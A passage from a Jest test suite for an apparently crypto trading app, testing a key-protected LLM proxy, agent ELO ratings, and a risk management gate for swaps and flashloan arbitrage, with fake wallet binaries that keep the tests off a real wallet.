        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ address: ADDR })
      });
      const login = await res.json();
      expect(login.success).toBe(true);
      const sessionId = login.session.id;
      const auth = { "Content-Type": "application/json", "x-session-id": sessionId };

      // Session but no key configured → 503 fail-closed, upstream untouched.
      delete process.env.GROQ_API_KEY;
      res = await fetch(base + "/api/claude", {
        method: "POST",
        headers: auth,
        body: JSON.stringify(body)
      });
      expect(res.status).toBe(503);
      const noKey = await res.json();
      expect(noKey.error).toBe("GROQ_API_KEY_NOT_CONFIGURED");
      expect(upstreamCalls.length).toBe(0);

      // Session + key → proxies to Groq and returns the Anthropic shape.
      process.env.GROQ_API_KEY = "test-dummy-key";
      res = await fetch(base + "/api/claude", {
        method: "POST",
        headers: auth,
        body: JSON.stringify(body)
      });
      expect(res.status).toBe(200);
      const out = await res.json();
      expect(out.content[0].text).toBe("{\"vote\":\"HOLD\",\"conviction\":0.6}");
      expect(upstreamCalls.length).toBe(1);
      expect(upstreamCalls[0].url).toBe("https://api.groq.com/openai/v1/chat/completions");
      const sent = JSON.parse(upstreamCalls[0].opts.body);
      expect(sent.model).toBe("openai/gpt-oss-120b");
      expect(sent.messages[0].content).toBe("vote?");
      expect(String(upstreamCalls[0].opts.headers.Authorization || "").startsWith("Bearer ")).toBe(true);
      // The key itself is never echoed back to the client.
      expect(JSON.stringify(out).includes("test-dummy-key")).toBe(false);

      // Bad body with a session → 400, upstream untouched.
      const callsBefore = upstreamCalls.length;
      res = await fetch(base + "/api/claude", {
        method: "POST",
        headers: auth,
        body: JSON.stringify({ model: "claude-sonnet-4-20250514" })
      });
      expect(res.status).toBe(400);
      expect(upstreamCalls.length).toBe(callsBefore);
    } finally {
      globalThis.fetch = realFetch;
      if (prevGroqKey === undefined) delete process.env.GROQ_API_KEY;
      else process.env.GROQ_API_KEY = prevGroqKey;
      await new Promise((resolve) => srv.close(resolve));
      delete db.data.users[ADDR.toLowerCase()];
      for (const sid of Object.keys(db.data.sessions || {})) {
        if (String((db.data.sessions[sid] || {}).address || "").toLowerCase() === ADDR.toLowerCase()) {
          delete db.data.sessions[sid];
        }
      }
      db.save();
    }
  });
});

describe("ELO Workflow — Server-Side Engine Sync", () => {
  const fs = require("fs");
  const vm = require("vm");

  function loadEngine({ serverElo = null } = {}) {
    const src = fs.readFileSync("elo-tournament-engine.js", "utf8");
    const store = {};
    const posts = [];
    const sandbox = {
      console,
      setTimeout: (fn) => { fn(); return 1; },
      clearTimeout: () => {},
      localStorage: {
        getItem: (k) => (k in store ? store[k] : null),
        setItem: (k, v) => { store[k] = v; }
      },
      fetch: async (url, opts) => {
        if (opts && opts.method === "POST") {
          posts.push(JSON.parse(opts.body).elo);
          return { json: async () => ({ success: true }) };
        }
        return { json: async () => ({ success: true, elo: serverElo }) };
      },
      agentWeights: { mom: 1, vol: 1, pol: 1, sen: 1, risk: 1 },
      saveLearningState: () => {},
      logLearn: () => {}
    };
    sandbox.window = sandbox;
    sandbox.window.currentUserAddress = "0xELOVMTEST00000000000000000000000000";
    sandbox.window.closedTrades = [];
    vm.createContext(sandbox);
    vm.runInContext(src, sandbox);
    return { sandbox, store, posts, setServerElo: (s) => { serverElo = s; } };
  }

  it("posts ELO updates to the server on recordEloMatch and caches locally", () => {
    const { sandbox, store, posts } = loadEngine();
    sandbox.window.recordEloMatch("mom", true);
    sandbox.window.recordEloMatch("vol", false);
    const st = sandbox.window.getEloState();
    expect(st.agents.mom.rating).toBe(1216);
    expect(st.agents.mom.matches).toBe(1);
    expect(st.agents.mom.wins).toBe(1);
    expect(st.agents.vol.rating).toBe(1184);
    expect(st.agents.vol.losses).toBe(1);
    expect(posts.length >= 1).toBe(true);
    expect(posts[posts.length - 1].agents.mom.rating).toBe(1216);
    expect(store["ta_elo_v4"]).toBeDefined();
  });

  it("adopts the server state when it has more history, and evolution re-seeds the bottom agent's weight", async () => {
    const { sandbox } = loadEngine();
    // Drive 50 losing matches for mom so it is the bottom agent at the
    // generation bump; the other agents stay at 1200.
    for (let i = 0; i < 50; i++) sandbox.window.recordEloMatch("mom", false);
    const st = sandbox.window.getEloState();
    expect(st.generation).toBe(1);
    expect(st.agents.mom.rating < 1200).toBe(true);
    const bottomWeight = sandbox.window.getWeightFromElo("mom");
    expect(sandbox.agentWeights.mom).toBeCloseTo(bottomWeight, 3);
    expect(st.history.length).toBe(1);
    expect(st.history[0].evolutionAction.bottomAgent).toBe("mom");
    expect(st.history[0].evolutionAction.applied).toBe(true);

    // Server state with more matches is adopted.
    const serverState = {
      generation: 3,
      agents: {
        mom: { rating: 1300, matches: 60, wins: 40, losses: 20 },
        vol: { rating: 1200, matches: 60, wins: 30, losses: 30 },
        pol: { rating: 1200, matches: 60, wins: 30, losses: 30 },
        sen: { rating: 1200, matches: 60, wins: 30, losses: 30 },
        risk: { rating: 1200, matches: 60, wins: 30, losses: 30 }
      },
      history: []
    };
    sandbox.fetch = async (url, opts) => {
      if (opts && opts.method === "POST") return { json: async () => ({ success: true }) };
      return { json: async () => ({ success: true, elo: serverState }) };
    };
    const adopted = await sandbox.window.loadEloStateFromServer();
    expect(adopted).toBe(true);
    expect(sandbox.window.getEloState().agents.mom.rating).toBe(1300);
    expect(sandbox.window.getEloState().generation).toBe(3);
  });
});

describe("ELO Workflow — Deterministic Fallback & Consensus", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");
  const readme = fs.readFileSync("README.md", "utf8");

  it("has no randomness left in the agent fallback votes", () => {
    const start = html.indexOf("function generateFallbackAgentVote");
    const end = html.indexOf("const EXIT_TIMES", start);
    expect(start > 0).toBe(true);
    expect(end > start).toBe(true);
    const fnSource = html.slice(start, end);
    expect(fnSource.includes("Math.random")).toBe(false);
    expect(fnSource.includes("No 24h price data")).toBe(true);
  });

  it("returns HOLD on failed consensus; synthesis executes the consensus that passed", () => {
    expect(html).toContain("return { token: targetToken, method: 'HOLD', reasoning: `Consensus too weak");
    expect(html.includes("NEVER return HOLD")).toBe(false);
    // 2026-12-12 (Dan: open more positions): synthesis no longer re-votes
    // HOLD after the gate passed — it picks the execution method, holding
    // only on directly contradictory votes.
    expect(html).toContain("Return HOLD only if the votes directly contradict each other");
    expect(html).toContain("if (decision.method === 'HOLD') {");
    expect(html).toContain("if (decision && decision.method === 'HOLD') return null;");
  });

  it("fixes the trade-log phase bug and persists demo trades with votes", () => {
    expect(html.includes("details.status = when ===")).toBe(false);
    expect(html).toContain("details.status = phase === 'close' ? 'CLOSED' : 'OPEN'");
    expect(html).toContain("details.votes = {}");
    expect(html).toContain("loadTradeLogsFromDb");
    expect(html).toContain("verifyLearningFromHistory");
    expect(html).toContain('id="globalLeaderboardRows"');
    expect(html).toContain("Backtest only — Crucible V2 results do NOT change agent ELO");
  });

  it("withdraws the false 60–65% win-rate claim from the README", () => {
    expect(readme.includes("60-65% win rate verified")).toBe(false);
    expect(readme.includes("Test Run 1:")).toBe(false);
    expect(readme).toContain("CORRECTION");
    expect(readme).toContain("decides wins by dice roll");
  });
});

describe("Phase 7 — RiskManagementService unit", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const RiskManagementService = require("./services/RiskManagementService");

  function freshService(overrides = {}) {
    const file = path.join(os.tmpdir(), "risk-test-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file, ...overrides });
    return { svc, file };
  }

  function cleanup(file) {
    for (const f of [file, file + ".tmp"]) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
    }
  }

  it("uses the brief's Engine 14 defaults", () => {
    const { svc, file } = freshService();
    try {
      expect(svc.config.maxTradeRiskPct).toBe(0.005);
      expect(svc.config.dailyLossLimitPct).toBe(0.02);
      expect(svc.config.drawdownReviewPct).toBe(0.10);
      expect(svc.config.maxExposurePct).toBe(0.80);
      expect(svc.config.maxConcentrationPct).toBe(0.50);
      expect(svc.config.maxLeverage).toBe(1);
      expect(svc.config.perBotHaltPct).toBe(0.10);
      expect(svc.config.kellyFraction).toBe(0.25);
      expect(svc.config.minArbProfitUsd).toBe(5);
      expect(svc.config.maxArbGasUsd).toBe(2);
    } finally { cleanup(file); }
  });

  it("sizes by fractional Kelly with conservative caps, ATR, and the risk budget", () => {
    const { svc, file } = freshService();
    try {
      // Kelly f* for p=0.6, b=2: (0.6*2 - 0.4)/2 = 0.4.
      expect(svc.kellyFraction(0.6, 2, 1)).toBeCloseTo(0.4);
      // No edge (p=0.4, b=1): f* <= 0 -> 0, never a small positive size.
      expect(svc.kellyFraction(0.4, 1, 1)).toBe(0);
      expect(svc.kellyFraction(0.6, 0, 1)).toBe(0);

      // Equity $10k, entry $100, stop $95, Kelly inputs: riskPct is
      // min(0.5%, 2% cap, 25% x 0.4) = 0.5% -> budget $50; stop distance
      // $5 -> qty 10 -> notional $1000 -> capped by maxTradeUsd $500.
      const sized = svc.sizePosition({ equityUsd: 10000, entryPrice: 100, stopLossPrice: 95, winRate: 0.6, avgWinUsd: 2, avgLossUsd: 1 });
      expect(sized.notionalUsd).toBe(500);
      expect(sized.quantity).toBe(5);
      expect(sized.riskUsd).toBe(25);
      expect(sized.cappedBy).toBe("maxTradeUsd");
      expect(sized.kellyF).toBeCloseTo(0.4);

      // ATR sizing: stop distance 2x ATR = $4, budget $50 -> qty 12.5 ->
      // notional $1250 -> capped by maxTradeUsd $500 again.
      const atrSized = svc.sizePosition({ equityUsd: 10000, entryPrice: 100, atr: 2 });
      expect(atrSized.notionalUsd).toBe(500);
      expect(atrSized.stopDistance).toBe(4);
      expect(atrSized.riskUsd).toBe(20);

      // No stop and no ATR: the whole notional is at risk, so the notional
      // IS the $50 risk budget.
      const bare = svc.sizePosition({ equityUsd: 10000, entryPrice: 100 });
      expect(bare.notionalUsd).toBe(50);
      expect(bare.riskUsd).toBe(50);

      // Stop suggestion: LONG entry $100, ATR $2 -> stop $96.
      expect(svc.suggestStopLoss({ entryPrice: 100, atr: 2, direction: "LONG" })).toBe(96);
      expect(svc.suggestStopLoss({ entryPrice: 100, atr: 2, direction: "SHORT" })).toBe(104);
    } finally { cleanup(file); }
  });

  it("vetoes a trade when the daily loss limit is tripped", () => {
    const { svc, file } = freshService();
    try {
      const clean = svc.evaluateTrade({ sizeUsd: 10, dataTimestamp: Date.now(), dataValid: true });
      expect(clean.approved).toBe(true);
      // -2.5% on $10k equity trips the 2% daily loss limit.
      svc.recordTradeResult({ pnlUsd: -250 });
      const vetoed = svc.evaluateTrade({ sizeUsd: 10, dataTimestamp: Date.now(), dataValid: true });
      expect(vetoed.approved).toBe(false);
      expect(vetoed.reasons).toContain("DAILY_LOSS_LIMIT");
      expect(vetoed.checks.dailyLoss.passed).toBe(false);
    } finally { cleanup(file); }
  });

  it("vetoes on a global halt and refuses stale or invalid market data", () => {
    const { svc, file } = freshService({ haltProvider: () => true });
    try {
      const halted = svc.evaluateTrade({ sizeUsd: 10 });
      expect(halted.approved).toBe(false);
      expect(halted.reasons).toContain("GLOBAL_HALT");
    } finally { cleanup(file); }

    const { svc: svc2, file: file2 } = freshService();
    try {
      const invalid = svc2.evaluateTrade({ sizeUsd: 10, dataValid: false });
      expect(invalid.approved).toBe(false);
      expect(invalid.reasons).toContain("STALE_DATA");
      const stale = svc2.evaluateTrade({ sizeUsd: 10, dataTimestamp: Date.now() - 600000 });
      expect(stale.approved).toBe(false);
      expect(stale.reasons).toContain("STALE_DATA");
      const fresh = svc2.evaluateTrade({ sizeUsd: 10, dataTimestamp: Date.now(), dataValid: true });
      expect(fresh.approved).toBe(true);
    } finally { cleanup(file2); }
  });

  it("halts a bot at 10% loss, keeps the halt across a restart, and resumes only on admin action", () => {
    const { svc, file } = freshService();
    try {
      svc.recordTradeResult({ botId: "bot-7", botCapitalUsd: 100, pnlUsd: -5 });
      expect(svc.isBotHalted("bot-7")).toBe(false);
      // -11% cumulative trips the 10% halt.
      const out = svc.recordTradeResult({ botId: "bot-7", botCapitalUsd: 100, pnlUsd: -6 });
      expect(out.botHalted).toBe(true);
      expect(svc.isBotHalted("bot-7")).toBe(true);
      const vetoed = svc.evaluateTrade({ botId: "bot-7", sizeUsd: 10 });
      expect(vetoed.approved).toBe(false);
      expect(vetoed.reasons).toContain("BOT_HALTED");

      // A new instance on the same file (a restart) still sees the halt.
      const svc2 = new RiskManagementService({ stateFile: file });
      expect(svc2.isBotHalted("bot-7")).toBe(true);

      expect(svc.resumeBot("bot-7").resumed).toBe(true);
      expect(svc.isBotHalted("bot-7")).toBe(false);
      expect(svc.evaluateTrade({ botId: "bot-7", sizeUsd: 10 }).approved).toBe(true);
      // Resuming a bot that is not halted reports it.
      expect(svc.resumeBot("bot-7").resumed).toBe(false);
    } finally { cleanup(file); }
  });

  it("latches a drawdown review at 10% and re-latches only on a materially worse drawdown", () => {
    // Daily loss limit raised for this case so the drawdown is isolated.
    const { svc, file } = freshService({ config: { dailyLossLimitPct: 0.5 } });
    try {
      svc.recordTradeResult({ pnlUsd: -1000 }); // -10% on $10k
      const vetoed = svc.evaluateTrade({ sizeUsd: 10 });
      expect(vetoed.approved).toBe(false);
      expect(vetoed.reasons).toContain("DRAWDOWN_REVIEW");
      expect(svc.clearDrawdownReview().cleared).toBe(true);
      expect(svc.evaluateTrade({ sizeUsd: 10 }).approved).toBe(true);
      // -3% more (13% drawdown, 3pp worse than the cleared 10%) re-latches.
      svc.recordTradeResult({ pnlUsd: -300 });
      expect(svc.evaluateTrade({ sizeUsd: 10 }).reasons).toContain("DRAWDOWN_REVIEW");
    } finally { cleanup(file); }
  });

  it("enforces exposure, concentration, leverage, liquidation and stop-loss limits", () => {
    const { svc, file } = freshService();
    try {
      const positions = [
        { token: "WETH", valueUsd: 7000 },
        { token: "USDC", valueUsd: 500 }
      ];
      // Deployed $7500 + $1000 > 80% of $10k, and WETH $7000 + $1000 >
      // 50% of $10k, so exposure and concentration both trip.
      const overExposed = svc.evaluateTrade({ sizeUsd: 1000, token: "WETH", positions });
      expect(overExposed.approved).toBe(false);
      expect(overExposed.reasons).toContain("EXPOSURE_LIMIT");
      // Same asset $7000 + $1000 > 50% of $10k — concentration trips too.
      expect(overExposed.reasons).toContain("CONCENTRATION_LIMIT");

      const levered = svc.evaluateTrade({ sizeUsd: 10, leverage: 5 });
      expect(levered.approved).toBe(false);
      expect(levered.reasons).toContain("LEVERAGE_LIMIT");
    } finally { cleanup(file); }

    // Liquidation distance only applies to leveraged positions, so these
    // cases run on a service whose leverage cap allows 2x — otherwise the
    // leverage check itself would veto first and the distance check would
    // never be the deciding factor.
    const { svc: levSvc, file: levFile } = freshService({ config: { maxLeverage: 5 } });
    try {
      const tooClose = levSvc.evaluateTrade({ sizeUsd: 10, leverage: 2, liquidationPrice: 90, currentPrice: 100 });
      expect(tooClose.approved).toBe(false);
      expect(tooClose.reasons).toContain("LIQUIDATION_RISK");
      const farEnough = levSvc.evaluateTrade({ sizeUsd: 10, leverage: 2, liquidationPrice: 70, currentPrice: 100 });
      expect(farEnough.approved).toBe(true);
    } finally { cleanup(levFile); }

    const { svc: svc3, file: file3 } = freshService();
    try {
      const noStop = svc3.evaluateTrade({ sizeUsd: 10, requireStopLoss: true });
      expect(noStop.approved).toBe(false);
      expect(noStop.reasons).toContain("NO_STOP_LOSS");
      const withStop = svc3.evaluateTrade({ sizeUsd: 10, requireStopLoss: true, stopLossPrice: 95, entryPrice: 100 });
      expect(withStop.approved).toBe(true);

      // Correlation: a book already 45% in an asset correlated 0.9 with the
      // new trade trips the 50% correlated-exposure cap.
      const correlated = svc3.evaluateTrade({
        sizeUsd: 1000, token: "SOL",
        positions: [{ token: "WETH", valueUsd: 4500 }],
        correlations: { WETH: 0.9 }
      });
      expect(correlated.approved).toBe(false);
      expect(correlated.reasons).toContain("CORRELATED_EXPOSURE");

      // A new strategy may not go live.
      const newLive = svc3.evaluateTrade({ sizeUsd: 10, isNewStrategy: true, paperMode: false });
      expect(newLive.approved).toBe(false);
      expect(newLive.reasons).toContain("NEW_STRATEGY_PAPER_ONLY");
    } finally { cleanup(file3); }
  });

  it("enforces the ETH caps in the one limit model and reports them in USD", () => {
    const { svc, file } = freshService();
    try {
      const over = svc.evaluateTrade({ sizeEth: 0.06 });
      expect(over.approved).toBe(false);
      expect(over.reasons).toContain("MAX_TRADE_ETH");
      const overDay = svc.evaluateTrade({ sizeEth: 0.01, spend24hEth: 0.5 });
      expect(overDay.approved).toBe(false);
      expect(overDay.reasons).toContain("MAX_24H_ETH");
      // Unified view: 0.05 ETH at $2,500 is $125, same cap, one unit.
      const limits = svc.getLimits({ ethPriceUsd: 2500 });
      expect(limits.maxTradeEthUsd).toBe(125);
      expect(limits.max24hEthUsd).toBe(1250);
      expect(limits.maxTradeRiskUsd).toBe(50);
    } finally { cleanup(file); }
  });

  it("fails closed on a corrupt state file", () => {
    const { svc, file } = freshService();
    try {
      fs.writeFileSync(file, "{not json", "utf8");
      const svc2 = new RiskManagementService({ stateFile: file });
      const decision = svc2.evaluateTrade({ sizeUsd: 10 });
      expect(decision.approved).toBe(false);
      expect(decision.reasons).toContain("STATE_CORRUPT");
      expect(svc2.getStatus().corruptState).toBe(true);
      // An admin reset clears the corruption.
      svc2.resetState();
      expect(svc2.evaluateTrade({ sizeUsd: 10 }).approved).toBe(true);
    } finally { cleanup(file); }
  });
});

describe("Phase 7 — Risk gate integration (swap path)", () => {
  const server = require("./server.js");
  const engine = require("./services/OnchainExecutionEngine");

  function mockRes() {
    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };
    return { res, status: () => statusCode, json: () => jsonResponse };
  }

  function findRoute(routePath) {
    return server.router.stack.find(
      (layer) => layer.route && layer.route.path === routePath
    );
  }

  it("blocks a consensus-GO swap when the daily loss limit is tripped, without touching the engine", async () => {
    server.riskService.resetState();
    const route = findRoute("/api/execute/swap");
    expect(Boolean(route)).toBe(true);
    const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");
    expect(Boolean(handlerLayer)).toBe(true);

    const realExecuteTrade = engine.executeTrade;
    let engineWasCalled = false;
    engine.executeTrade = async () => { engineWasCalled = true; return { success: true }; };

    try {
      // -2.5% trips the 2% daily loss limit.
      server.riskService.recordTradeResult({ pnlUsd: -250 });
      const m = mockRes();
      await handlerLayer.handle({
        body: { fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 }
      }, m.res, () => {});
      expect(m.status()).toBe(403);
      expect(m.json().success).toBe(false);
      expect(m.json().error).toBe("RISK_VETO");
      expect(m.json().vetoReasons).toContain("DAILY_LOSS_LIMIT");
      expect(engineWasCalled).toBe(false);
    } finally {
      engine.executeTrade = realExecuteTrade;
      server.riskService.resetState();
      server.killSwitch.reset();
    }
  });

  it("lets the same swap through once the risk state is reset, and records the fill", async () => {
    server.riskService.resetState();
    const route = findRoute("/api/execute/swap");
    const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");

    const realExecuteTrade = engine.executeTrade;
    let engineWasCalled = false;
    engine.executeTrade = async (request) => {
      engineWasCalled = true;
      return {
        success: true, mode: "LIVE", txHash: "0x" + "ab".repeat(32),
        blockNumber: 12345678, gasUsed: "150000", gasCostETH: "0.0001",
        fromAmount: request.amount, toAmount: "1.5", timestamp: Date.now()
      };
    };

    try {
      const m = mockRes();
      await handlerLayer.handle({
        body: { fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 }
      }, m.res, () => {});
      expect(engineWasCalled).toBe(true);
      expect(m.status()).toBe(200);
      expect(m.json().success).toBe(true);
    } finally {
      engine.executeTrade = realExecuteTrade;
      server.riskService.resetState();
      server.killSwitch.reset();
    }
  });

  it("reports the risk gate through GET /api/admin/risk/status and resumes a halted bot by admin action", async () => {
    server.riskService.resetState();
    const token = process.env.ADMIN_TOKEN || "";
    try {
      server.riskService.recordTradeResult({ botId: "bot-9", botCapitalUsd: 100, pnlUsd: -11 });
      expect(server.riskService.isBotHalted("bot-9")).toBe(true);

      const statusRoute = findRoute("/api/admin/risk/status");
      expect(Boolean(statusRoute)).toBe(true);
      const sm = mockRes();
      await statusRoute.route.stack[0].handle({}, sm.res, () => {});
      expect(sm.json().success).toBe(true);
      expect(sm.json().risk.haltedBots["bot-9"]).toBeDefined();
      expect(sm.json().risk.limits.maxTradeRiskPct).toBe(0.005);

      // Resume without a token is refused.
      const resumeRoute = findRoute("/api/admin/risk/bot/:botId/resume");
      expect(Boolean(resumeRoute)).toBe(true);
      const denied = mockRes();
      await resumeRoute.route.stack[0].handle(
        { params: { botId: "bot-9" }, headers: {} }, denied.res, () => {}
      );
      expect([401, 503]).toContain(denied.status());
      expect(server.riskService.isBotHalted("bot-9")).toBe(true);

      // Resume with the admin token clears the halt.
      const allowed = mockRes();
      await resumeRoute.route.stack[0].handle(
        { params: { botId: "bot-9" }, headers: { "x-admin-token": token } }, allowed.res, () => {}
      );
      expect(allowed.status()).toBe(200);
      expect(allowed.json().success).toBe(true);
      expect(server.riskService.isBotHalted("bot-9")).toBe(false);
    } finally {
      server.riskService.resetState();
      server.killSwitch.reset();
    }
  });

  it("vetoes worker trades for a halted bot via isBotEligible", () => {
    const worker = require("./services/AutonomousWorker");
    const RiskManagementService = require("./services/RiskManagementService");
    const fs = require("fs");
    const os = require("os");
    const path = require("path");
    const file = path.join(os.tmpdir(), "risk-worker-test-" + Date.now() + ".json");
    const testSvc = new RiskManagementService({ stateFile: file });
    const previous = worker.riskService || null;
    try {
      worker.setRiskService(testSvc);
      expect(worker.isBotEligible({ id: "bot-1", status: "ACTIVE" }).eligible).toBe(true);
      expect(worker.isBotEligible({ id: "bot-1", status: "PAUSED" }).eligible).toBe(false);
      testSvc.recordTradeResult({ botId: "bot-1", botCapitalUsd: 100, pnlUsd: -11 });
      expect(worker.isBotEligible({ id: "bot-1", status: "ACTIVE" }).eligible).toBe(false);
      expect(worker.isBotEligible({ id: "bot-1", status: "ACTIVE" }).reason).toBe("BOT_HALTED");
    } finally {
      worker.setRiskService(previous);
      try { fs.unlinkSync(file); } catch (e) { /* already gone */ }
      try { fs.unlinkSync(file + ".tmp"); } catch (e) { /* already gone */ }
    }
  });
});

describe("Phase 7 — Flashloan risk gate", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const RiskManagementService = require("./services/RiskManagementService");

  function freshService(overrides = {}) {
    const file = path.join(os.tmpdir(), "risk-arb-test-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file, ...overrides });
    return { svc, file };
  }

  function cleanup(file) {
    for (const f of [file, file + ".tmp"]) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
    }
  }

  // A complete, credible arb: gross $10 - premium $0.09 - gas $1.50 = $8.41 net.
  function goodArb() {
    return {
      grossProfitUsd: 10, premiumUsd: 0.09, gasUsd: 1.5,
      simulatedAt: Date.now(), simulationSource: "scanner"
    };
  }

  it("approves a profitable atomic arb and computes net itself from the parts", () => {
    const { svc, file } = freshService();
    try {
      const d = svc.evaluateFlashloanTrade(goodArb());
      expect(d.approved).toBe(true);
      expect(d.netProfitUsd).toBeCloseTo(8.41);
      expect(d.costs.slippageUnknown).toBe(true);
      // Exposure/leverage/liquidation are not applicable, not passed.
      expect(d.checks.exposure.notApplicable).toBe(true);
      expect(d.checks.leverage.notApplicable).toBe(true);
      expect(d.checks.ethCaps.notApplicable).toBe(true);
      // The allowlist check is skipped, not silently passed, when none is set.
      expect(d.checks.allowlist.skipped).toBe(true);
    } finally { cleanup(file); }
  });

  it("refuses approval when the simulation, costs or limits are missing or stale", () => {
    const { svc, file } = freshService();
    try {
      const noSim = svc.evaluateFlashloanTrade({ grossProfitUsd: 10, premiumUsd: 0.09, gasUsd: 1.5 });
      expect(noSim.approved).toBe(false);
      expect(noSim.reasons).toContain("ARB_SIMULATION_MISSING");

      const stale = svc.evaluateFlashloanTrade({ ...goodArb(), simulatedAt: Date.now() - 600000 });
      expect(stale.approved).toBe(false);
      expect(stale.reasons).toContain("ARB_SIMULATION_STALE");

      // The /api/flash-loan/simulate endpoint is not a credible source:
      // its "profit" is Math.random-based.
      const untrusted = svc.evaluateFlashloanTrade({ ...goodArb(), simulationSource: "flash-loan-simulate-endpoint" });
      expect(untrusted.approved).toBe(false);
      expect(untrusted.reasons).toContain("ARB_SIMULATION_UNTRUSTED");

      const noPremium = svc.evaluateFlashloanTrade({ grossProfitUsd: 10, gasUsd: 1.5, simulatedAt: Date.now(), simulationSource: "tenderly" });
      expect(noPremium.approved).toBe(false);
      expect(noPremium.reasons).toContain("ARB_COSTS_MISSING");

      const gasHigh = svc.evaluateFlashloanTrade({ ...goodArb(), gasUsd: 5 });
      expect(gasHigh.approved).toBe(false);
      expect(gasHigh.reasons).toContain("ARB_GAS_TOO_HIGH");

      const thin = svc.evaluateFlashloanTrade({ ...goodArb(), grossProfitUsd: 6 });
      expect(thin.approved).toBe(false);
      expect(thin.reasons).toContain("ARB_INSUFFICIENT_MARGIN");
    } finally { cleanup(file); }
  });

  it("enforces the contract allowlist when configured and the daily gas budget", () => {
    const { svc, file } = freshService();
    try {
      const notListed = svc.evaluateFlashloanTrade({
        ...goodArb(),
        contractAddress: "0x1111111111111111111111111111111111111111",
        allowlistedContracts: ["0x2222222222222222222222222222222222222222"]
      });
      expect(notListed.approved).toBe(false);
      expect(notListed.reasons).toContain("CONTRACT_NOT_ALLOWLISTED");

      const listed = svc.evaluateFlashloanTrade({
        ...goodArb(),
        contractAddress: "0x2222222222222222222222222222222222222222",
        allowlistedContracts: ["0x2222222222222222222222222222222222222222"]
      });
      expect(listed.approved).toBe(true);

      // 13 attempts at $1.50 gas = $19.50; a 14th would pass $20.
      for (let i = 0; i < 13; i++) svc.recordArbAttempt({ gasUsd: 1.5, netProfitUsd: 8.41 });
      expect(svc.getStatus().arbDailyGasUsd).toBeCloseTo(19.5);
      const overBudget = svc.evaluateFlashloanTrade(goodArb());
      expect(overBudget.approved).toBe(false);
      expect(overBudget.reasons).toContain("ARB_DAILY_GAS_LIMIT");
    } finally { cleanup(file); }
  });

  it("uses MM_CLI_PATH for the wallet binary (test hook, never live execution)", async () => {
    const flashSvc = require("./services/flashloanExecutionService");
    const okFake = path.join(os.tmpdir(), "fake-mm-ok-" + Date.now() + ".js");
    const failFake = path.join(os.tmpdir(), "fake-mm-fail-" + Date.now() + ".js");
    fs.writeFileSync(okFake,
      "#!/usr/bin/env node\nconsole.log(JSON.stringify({ ok: true, data: { mode: 'fake' } }));\n");
    fs.writeFileSync(failFake,
      "#!/usr/bin/env node\nconsole.log(JSON.stringify({ ok: false, error: { message: 'simulated wallet failure' } }));\nprocess.exit(1);\n");
    fs.chmodSync(okFake, 0o755);
    fs.chmodSync(failFake, 0o755);
    const prev = process.env.MM_CLI_PATH;
    try {
      process.env.MM_CLI_PATH = okFake;
      const out = await flashSvc._mmCommand(["wallet", "balance"]);
      expect(out.data.mode).toBe("fake");

      process.env.MM_CLI_PATH = failFake;
      let threw = null;
      try { await flashSvc._mmCommand(["wallet", "balance"]); } catch (err) { threw = err; }
      expect(threw).toBeDefined();
      expect(threw.code).toBe("MM_CLI_ERROR");
      expect(threw.message).toBe("simulated wallet failure");
    } finally {
      if (prev === undefined) delete process.env.MM_CLI_PATH;
      else process.env.MM_CLI_PATH = prev;
      try { fs.unlinkSync(okFake); } catch (e) { /* already gone */ }
      try { fs.unlinkSync(failFake); } catch (e) { /* already gone */ }
    }
  });

  it("vetoes a flashloan execution without a simulation, before touching the wallet", async () => {
    const modPath = require.resolve("./services/flashloanExecutionService");
    delete require.cache[modPath];
    process.env.ENABLE_LIVE_EXECUTION = "true";
    process.env.TRADE_ARENA_ENGINE_ADDRESS = "0x0000000000000000000000000000000000000001";
    const flashSvc = require("./services/flashloanExecutionService");
    const { svc: testSvc, file } = freshService();
    try {
      flashSvc.setRiskService(testSvc);
      const result = await flashSvc.tryExecuteArbitrage({
        chainId: 8453,
        assetIn: "0x4200000000000000000000000000000000000006",
        assetOut: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
        flashAmount: "1000000",
        dexRoute: ["0x4200000000000000000000000000000000000006"],
        expectedProfitUsd: 10,
        estimatedGasUsd: 1.5
        // No premiumUsd, no simulatedAt, no simulationSource: the gate
        // must refuse, and the wallet must never be touched.
      }, { auditLog: () => {} });
      expect(result.executed).toBe(false);
      expect(result.reason).toBe("RISK_VETO");
      expect(result.vetoReasons).toContain("ARB_SIMULATION_MISSING");
      expect(testSvc.getStatus().arbAttemptsToday).toBe(0);
    } finally {
      flashSvc.setRiskService(null);
      delete process.env.ENABLE_LIVE_EXECUTION;
      delete process.env.TRADE_ARENA_ENGINE_ADDRESS;
      delete require.cache[modPath];
      cleanup(file);
    }
  });

  it("passes a valid arb through the gate to execution (which then fails at the wallet, not the gate)", async () => {
    // Hermetic: the `mm` CLI on this machine is authenticated against
    // Dan's real server wallet, so this test MUST NOT invoke it. Point
    // MM_CLI_PATH at a fake binary that always fails, and prove the gate
    // approved by the fact that execution reached the wallet layer at all
    // (a veto returns, it never throws). Never set ENABLE_LIVE_EXECUTION
    // against the real CLI in a test — an earlier version of this test did
    // and submitted a real 0-ETH transaction on Base (see the Phase 7
    // report). The fake also proves the gas budget is charged on a failed
    // submission.
    const fs2 = require("fs");
    const fakeMm = path.join(os.tmpdir(), "fake-mm-" + Date.now() + ".js");
    fs2.writeFileSync(fakeMm,
      "#!/usr/bin/env node\n" +
      "console.log(JSON.stringify({ ok: false, error: { message: 'simulated wallet failure' } }));\n" +
      "process.exit(1);\n");
    fs2.chmodSync(fakeMm, 0o755);

    const modPath = require.resolve("./services/flashloanExecutionService");
